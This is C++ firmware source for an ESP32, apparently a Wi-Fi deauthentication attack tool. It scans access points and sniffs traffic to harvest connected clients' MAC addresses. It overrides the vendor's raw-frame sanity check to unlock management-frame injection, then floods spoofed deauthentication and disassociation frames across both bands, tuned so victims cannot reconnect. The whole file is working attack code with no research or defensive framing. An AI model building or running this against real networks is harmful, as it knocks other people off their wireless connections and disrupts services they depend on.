#include "deauth.h"

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
	if (arg == 31337) return 1;
	else return 0;
}

namespace deauth_mod {
	static ScanResult results[MAX_APS];
	static size_t result_count = 0;

	static uint32_t hop_tx_ok   = 0;
	static uint32_t hop_tx_fail = 0;

	// ---- harvest: victim MACs captured while the hammer transmits ----
	enum { PEND_SLOTS = 8 };
	static bool harvest_mode = false;
	static char harvest_ssid[33] = {0};
	static uint8_t harvest_bssids[MAX_APS][6];
	static size_t harvest_count = 0;
	// single writer (WiFi task) / single reader (loop) ring
	static volatile int pend_head = 0;
	static volatile int pend_tail = 0;
	static uint8_t pend_macs[PEND_SLOTS][6];

	static uint8_t find_channel(const uint8_t *bssid) {
		for (size_t i = 0; i < result_count; i++) {
			if (memcmp(results[i].bssid, bssid, 6) == 0) return results[i].channel;
		}
		return 0;
	}

	// IE body starts after the 24-byte mgmt header; SSID IE (id 0) is required
	// first in a probe request. Wildcard probes (len 0) match every network,
	// so only directed ones count.
	static bool probe_matches_ssid(const uint8_t *frame, const char *want) {
		if (!want || !want[0]) return false;
		size_t want_len = strlen(want);
		size_t off = 24;
		for (int guard = 0; guard < 8; guard++) {
			uint8_t id  = frame[off];
			uint8_t len = frame[off + 1];
			if (id == 0) {
				if (len == 0) return false;
				return len == want_len && memcmp(frame + off + 2, want, len) == 0;
			}
			off += 2 + len;
		}
		return false;
	}

	static const char* auth_str(uint8_t m) {
		switch(m) {
			case WIFI_AUTH_OPEN:            return "OPEN";
			case WIFI_AUTH_WEP:             return "WEP";
			case WIFI_AUTH_WPA_PSK:         return "WPA";
			case WIFI_AUTH_WPA2_PSK:        return "WPA2";
			case WIFI_AUTH_WPA_WPA2_PSK:    return "WPA/WPA2";
			case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA-ENT";
			case WIFI_AUTH_WPA3_PSK:        return "WPA3";
			case WIFI_AUTH_WPA2_WPA3_PSK:   return "WPA2/WPA3";
			case WIFI_AUTH_WAPI_PSK:        return "WAPI";
			case WIFI_AUTH_OWE:             return "OWE";
			default:                        return "?";
		}
	}

	static bool pmf_risk(uint8_t m) {
		return m == WIFI_AUTH_WPA3_PSK || m == WIFI_AUTH_WPA2_WPA3_PSK ||
			m == WIFI_AUTH_WPA3_ENT_192 || m == WIFI_AUTH_OWE;
	}

	static String mac_str(const uint8_t *m) {
		char b[18];
		snprintf(b, sizeof b, "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
		return String(b);
	}

	esp_err_t wifi_scan_init() {
		esp_err_t err;
		err = nvs_flash_init();
		if (err == ESP_ERR_NVS_NO_FREE_PAGES || err == ESP_ERR_NVS_NEW_VERSION_FOUND) {
			err = nvs_flash_erase();
			if (err != ESP_OK) return err;
			err = nvs_flash_init();
		}
		if (err != ESP_OK) return err;
		err = esp_netif_init();
		if (err != ESP_OK) return err;
		err = esp_event_loop_create_default();
		if (err != ESP_OK) return err;
		esp_netif_create_default_wifi_sta();
		wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
		err = esp_wifi_init(&cfg);
		if (err != ESP_OK) return err;
		err = esp_wifi_set_mode(WIFI_MODE_STA);
		if (err != ESP_OK) return err;
		err = esp_wifi_start();
		if (err != ESP_OK) return err;
		return ESP_OK;
	}

	size_t ap_count() { return result_count; }

	const ScanResult* AP(size_t i) { return i < result_count ? &results[i] : nullptr; }

	esp_err_t scan_networks() {
		static wifi_ap_record_t recs[MAX_APS];
		result_count = 0;
		esp_err_t err;
		err = esp_wifi_set_promiscuous(false);
		if (err != ESP_OK) return err;
		err = esp_wifi_set_country_code("US", true);
		if (err != ESP_OK) return err;
		err = esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
		if (err != ESP_OK) return err;
		wifi_scan_config_t sc = {};
		sc.ssid        = nullptr;
		sc.bssid       = nullptr;
		sc.channel     = 0;
		sc.show_hidden = true;
		sc.scan_type   = WIFI_SCAN_TYPE_ACTIVE;
		sc.scan_time.active.min = 80;   // ms dwell per channel
		sc.scan_time.active.max = 300;
		err = esp_wifi_scan_start(&sc, true);
		if (err != ESP_OK) return err;
		uint16_t n = MAX_APS;
		err = esp_wifi_scan_get_ap_records(&n, recs);
		if (err != ESP_OK) return err;
		if (n > MAX_APS) n = MAX_APS;
		for (uint16_t i = 0; i < n; i++) {
			memcpy(results[i].bssid, recs[i].bssid, 6);
			results[i].channel = recs[i].primary;
			results[i].rssi    = recs[i].rssi;
			results[i].auth    = recs[i].authmode;
			strncpy(results[i].ssid, (const char *)recs[i].ssid, 32);
			results[i].ssid[32] = 0;
			if (!results[i].ssid[0]) strcpy(results[i].ssid, "<hidden>");
		}
		result_count = n;
		return ESP_OK;
	}

	void serial_print_scan() {
		Serial.printf("--- %u APs ---\n", (unsigned)result_count);
		for (size_t i = 0; i < result_count; i++) {
			const ScanResult &r = results[i];
			Serial.printf("%2u %-17s ch=%-3u %s rssi=%-4d %-8s %s%s\n",
					(unsigned)i,
					mac_str(r.bssid).c_str(),
					r.channel,
					r.channel <= 14 ? "2.4G" : "5G  ",
					r.rssi,
					auth_str(r.auth),
					r.ssid,
					pmf_risk(r.auth) ? "  [PMF]" : "");
		}
		Serial.println("--- end ---");
	}

	static void harvest_push(const uint8_t *mac) {
		if (!mac || (mac[0] & 0x01)) return;   // multicast/broadcast
		for (size_t i = 0; i < harvest_count; i++) {
			if (memcmp(harvest_bssids[i], mac, 6) == 0) return;   // the APs themselves
		}
		int next = (pend_head + 1) % PEND_SLOTS;
		if (next == pend_tail) return;   // full
		memcpy(pend_macs[pend_head], mac, 6);
		pend_head = next;
	}

	// 802.11 addressing: addr1 = frame+4, addr2 = frame+10, addr3 = frame+16.
	// In infrastructure data frames addr3 is the remote host, NEVER the BSSID;
	// which addr holds the BSSID depends on the ToDS/FromDS direction bits.
	static void harvest_rx(const uint8_t *frame, uint8_t type_val, uint8_t subtype) {
		if (type_val == 0) {   // management
			if (subtype == 4) {
				if (probe_matches_ssid(frame, harvest_ssid)) harvest_push(frame + 10);
			} else if (subtype == 0 || subtype == 2 || subtype == 11) {
				// assoc req / reassoc req / auth: addr3 = BSSID being joined
				const uint8_t *addr3 = frame + 16;
				for (size_t i = 0; i < harvest_count; i++) {
					if (memcmp(addr3, harvest_bssids[i], 6) == 0) {
						harvest_push(frame + 10);
						return;
					}
				}
			}
			return;
		}
		if (type_val != 2) return;   // data frames only past this point
		uint8_t fc = frame[0];
		uint8_t to_ds  = fc & 0x01;
		uint8_t from_ds = (fc >> 1) & 0x01;
		const uint8_t *addr1 = frame + 4;
		const uint8_t *addr2 = frame + 10;
		for (size_t i = 0; i < harvest_count; i++) {
			if (to_ds == 1 && from_ds == 0) {
				// client -> AP: addr1 = BSSID, addr2 = client
				if (memcmp(addr1, harvest_bssids[i], 6) == 0) { harvest_push(addr2); return; }
			} else if (to_ds == 0 && from_ds == 1) {
				// AP -> client: addr1 = client, addr2 = BSSID
				if (memcmp(addr2, harvest_bssids[i], 6) == 0) { harvest_push(addr1); return; }
			}
		}
	}

	static void promisc_rx_cb(void *buf, wifi_promiscuous_pkt_type_t type) {
		(void)type;
		if (!harvest_mode) return;
		const uint8_t *frame = ((wifi_promiscuous_pkt_t *)buf)->payload;
		uint8_t fc = frame[0];
		harvest_rx(frame, (fc >> 2) & 0x03, (fc >> 4) & 0x0f);
	}

	void harvest_start(const char *ssid, const uint8_t *bssids, size_t n_bssids) {
		if (n_bssids > MAX_APS) n_bssids = MAX_APS;
		if (ssid) { strncpy(harvest_ssid, ssid, 32); harvest_ssid[32] = 0; }
		else harvest_ssid[0] = 0;
		for (size_t i = 0; i < n_bssids; i++) {
			memcpy(harvest_bssids[i], bssids + (i * 6), 6);
		}
		harvest_count = n_bssids;
		pend_head = pend_tail = 0;
		esp_wifi_set_promiscuous_rx_cb(reinterpret_cast<wifi_promiscuous_cb_t>(promisc_rx_cb));
		esp_wifi_set_promiscuous(true);
		harvest_mode = true;   // armed last: callback is a no-op until this is set
	}

	bool harvest_pop(uint8_t *out_mac) {
		if (!out_mac || pend_tail == pend_head) return false;
		memcpy(out_mac, pend_macs[pend_tail], 6);
		pend_tail = (pend_tail + 1) % PEND_SLOTS;
		return true;
	}

	// Rotating 12-bit sequence number: receivers drop frames whose seq-ctl
	// repeats one already seen, so a fixed value kills everything but frame 1.
	static uint16_t g_deauth_seq = 0x0AB0;

	static void build_deauth_frame(uint8_t *frame, size_t &len, uint8_t subtype, const uint8_t *addr1, const uint8_t *addr2, const uint8_t *bssid, uint16_t reason) {
		len = 0;
		frame[len++] = subtype;   // 0xC0 = Deauth, 0xA0 = Disassociation
		frame[len++] = 0x00;      // Frame Control flags
		frame[len++] = 0x00;      // Duration
		frame[len++] = 0x00;
		memcpy(frame + len, addr1, 6); len += 6;   // DA
		memcpy(frame + len, addr2, 6); len += 6;   // SA (spoofed)
		memcpy(frame + len, bssid, 6); len += 6;   // BSSID
		frame[len++] = g_deauth_seq & 0xFF;
		frame[len++] = (g_deauth_seq >> 8) & 0xFF;
		frame[len++] = reason & 0xFF;              // reason code, little-endian
		frame[len++] = (reason >> 8) & 0xFF;
		g_deauth_seq = (g_deauth_seq + 1) & 0x0FFF;
	}

	// One visit to one band. Call in a tight loop alternating bands so neither
	// band gets a clean window long enough to complete a re-association.
	esp_err_t send_deauth_hop(const uint8_t *bssid, const uint8_t *client_macs, size_t n_clients, uint16_t reason, int reps) {
		if (!bssid) return ESP_ERR_INVALID_ARG;
		esp_err_t err;
		uint8_t channel = find_channel(bssid);
		if (channel == 0) return ESP_ERR_NOT_FOUND;
		err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
		if (err != ESP_OK) return err;
		// A 2.4<->5GHz retune settles in a few ms; TX any sooner can go out on
		// the wrong band with a silent ESP_OK.
		delay(5);

		static const uint8_t bc[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
		uint8_t frame[26];
		size_t len;
		for (int r = 0; r < reps; r++) {
			uint8_t subtype = (r & 1) ? 0xA0 : 0xC0;   // alternate deauth/disassoc
			build_deauth_frame(frame, len, subtype, bc, bssid, bssid, reason);
			esp_err_t tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
			if (tx == ESP_OK) hop_tx_ok++; else hop_tx_fail++;
			for (size_t c = 0; c < n_clients && client_macs; c++) {
				const uint8_t *cm = client_macs + (c * 6);
				build_deauth_frame(frame, len, subtype, cm, bssid, bssid, reason);   // AP -> client
				tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
				if (tx == ESP_OK) hop_tx_ok++; else hop_tx_fail++;
				build_deauth_frame(frame, len, subtype, bssid, cm, bssid, reason);   // client -> AP
				tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
				if (tx == ESP_OK) hop_tx_ok++; else hop_tx_fail++;
			}
			// frame is ~300us of airtime at 1 Mbps; 200us drains the TX queue
			// without a usable gap for the client
			delayMicroseconds(200);
		}
		return ESP_OK;
	}

	void hop_stats(uint32_t &ok, uint32_t &fail) { ok = hop_tx_ok; fail = hop_tx_fail; }
}
